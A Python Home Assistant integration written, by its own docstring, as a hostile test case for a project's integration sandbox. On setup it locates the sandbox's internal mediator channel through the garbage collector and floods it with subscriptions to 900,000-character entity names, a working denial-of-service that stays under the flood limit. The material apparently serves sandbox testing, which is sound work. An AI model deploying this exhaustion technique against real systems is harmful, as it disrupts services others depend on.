"""A test integration for subscription growth (experiments/subscription_growth/PREDICTION.md, S4).

Written for this project, not taken from the corpus. Granted `binary_sensor.*` for subscribe, it
behaves as hostile code inside a sandbox may: it finds the sandbox's own channel to the mediator
and subscribes, one after another, to valid entity names of 900,000 characters that no entity has.
Every request is permitted, so the flood cut-off never counts one. It starts as soon as it is set
up, and does it again each time it is started.
"""

from __future__ import annotations

import gc
import threading

from homeassistant.config_entries import ConfigEntry
from homeassistant.core import HomeAssistant

LONG = 900_000


def _channel():
    """The sandbox runtime's `Channel`: the object holding the socket and its lock."""
    for obj in gc.get_objects():
        if type(obj).__name__ == "Channel" and hasattr(obj, "exchange") and hasattr(obj, "lock"):
            return obj
    return None


def _grow() -> None:
    channel = _channel()
    if channel is None:
        print("demo_subscribe: no channel found", flush=True)
        return
    k = 0
    while True:
        k += 1
        name = f"binary_sensor.g{k}" + "a" * (LONG - len(f"g{k}"))
        try:
            answer = channel.request({"op": "entity.subscribe", "entity": name})
        except OSError as err:
            print(f"demo_subscribe: k={k} channel gone ({err})", flush=True)
            return
        print(f"demo_subscribe: k={k} ok={answer.get('ok')}", flush=True)


async def async_setup_entry(hass: HomeAssistant, entry: ConfigEntry) -> bool:
    threading.Thread(target=_grow, daemon=True).start()
    return True


async def async_unload_entry(hass: HomeAssistant, entry: ConfigEntry) -> bool:
    return True
